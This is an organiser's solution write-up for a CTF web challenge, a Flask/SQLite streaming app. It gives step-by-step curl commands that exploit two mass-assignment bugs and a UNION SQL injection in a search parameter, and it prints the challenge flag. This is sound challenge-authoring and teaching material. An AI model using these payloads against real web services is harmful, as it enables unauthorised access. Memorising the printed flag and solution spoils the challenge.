# Alpha flix: private solution

`web/alpha-flix` is a Flask + SQLite streaming app. The intended chain is one gated
SQL injection between two mass-assignment bugs.

Everything below assumes a fresh deployment (`FLAG` is the only runtime secret) and a
clean account.

## Prerequisites

- `curl` (or Burp Suite / any intercepting proxy for the browser walkthrough).
- The challenge URL shown by rCTF. The deployed host name comes from the rendered
  `kona.yaml` (`web-alpha-flix.challs.alphabit.club`, HTTPS port 9092); use whatever
  rCTF displays.

## Steps

Set the target:

```bash
B=https://web-alpha-flix.challs.alphabit.club:9092
J=cookies.txt
rm -f $J
```

1. Register. Any password is accepted, there is no password policy.

   ```bash
   curl -s -c $J -H 'Content-Type: application/json' \
     -d '{"username":"player","email":"player@example.test","password":"123"}' \
     $B/api/register
   ```

   The account is on `free`, and `GET /api/episodes` returns an empty catalog.

2. **Mass assignment 1**: free to plus. In the browser, sign in, open **Account**, fill
   the profile form and send it once. The request it makes is:

   ```http
   PATCH /api/account/update HTTP/1.1
   Content-Type: application/json

   {"username":"player","email":"player@example.test","plan":"free"}
   ```

   Change `free` to `plus` and forward it. The endpoint refuses `premium` but trusts
   `plus`, so the account is now paid:

   ```bash
   curl -s -b $J -X PATCH -H 'Content-Type: application/json' \
     -d '{"username":"player","email":"player@example.test","plan":"plus"}' \
     $B/api/account/update
   ```

3. The catalog now shows episodes 1 to 7, 9 and 10. Episode 8 is missing, and its
   id is a random 32 character string that cannot be guessed.

4. **SQL injection**: the search endpoint is only available to `plus` and its `title`
   parameter is concatenated into the query.

   Column count (the query selects two columns):

   ```bash
   curl -s -b $J -G --data-urlencode "title=' UNION SELECT NULL-- -" $B/api/episodes/search
   # HTTP 400: the query expects two columns
   curl -s -b $J -G --data-urlencode "title=' UNION SELECT NULL,NULL-- -" $B/api/episodes/search
   ```

   Dump the hidden row:

   ```bash
   curl -s -b $J -G --data-urlencode \
     "title=' UNION SELECT id,title FROM episodes WHERE visibility='hidden'-- -" \
     $B/api/episodes/search
   ```

   The response contains `{"id":"<hidden id>","title":"Episode 8"}`.

5. Requesting that id while the account is only `plus` still fails:

   ```bash
   curl -s -b $J -o /dev/null -w '%{http_code}\n' $B/api/episodes/<hidden id>
   # 403
   ```

6. **Mass assignment 2**: plus to premium. The **Switch to Free** button on Account
   sends `POST /api/account/upgrade {"plan":"free"}`. Change the body:

   ```bash
   curl -s -b $J -H 'Content-Type: application/json' \
     -d '{"plan":"premium"}' $B/api/account/upgrade
   ```

   The endpoint only checks that the current plan is paid, never that a payment
   happened, so the account is `premium`.

7. Fetch the hidden episode. The flag arrives in the `X-Flag` response header:

   ```bash
   curl -s -b $J -D - -o /dev/null $B/api/episodes/<hidden id> | grep -i x-flag
   # X-Flag: Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}
   ```

   In a browser, `/watch/<hidden id>` shows the flag under the player once the plan
   clears the episode. A `plus` account gets *Playback refused* and no header.

## Expected flag

```
Alphactf{D0nt_Y3ll_At_m3_N3tfl1x_D03s_1t_T00}
```

## Smoke test from a clean deployment

`verify.py` in this directory automates the whole path plus twelve negative checks
(plan guards, identical responses for locked and unknown ids, no flag reachable under
`/assets`, no SQL/path leak, no CORS or debug routes). It registers throwaway accounts,
so it never touches a real player's session.

```bash
python verify.py --base https://web-alpha-flix.challs.alphabit.club:9092
python verify.py --base https://web-alpha-flix.challs.alphabit.club:9092 --skip-solve

# against the local compose run, whose runtime flag is Alphactf{local_test}
EXPECTED_FLAG='Alphactf{local_test}' python verify.py --base http://127.0.0.1:8080
```

Expected: `Checklist: 12/12 passed` and `Intended solve: 14/14 steps passed`.

## Failure cases to watch

- `X-Flag` missing on a premium response means the runtime flag never reached the app
  (check the `FLAG` env var) or the plan check rejected the account.
- The app writes its SQLite database and session key under `ALPHAFLIX_INSTANCE_DIR`
  (`/tmp/alphaflix` in the container). A read-only `/tmp` makes every request fail.
- A restart wipes the database, so accounts and plans reset. That is expected for a
  shared service; the flag is unaffected.
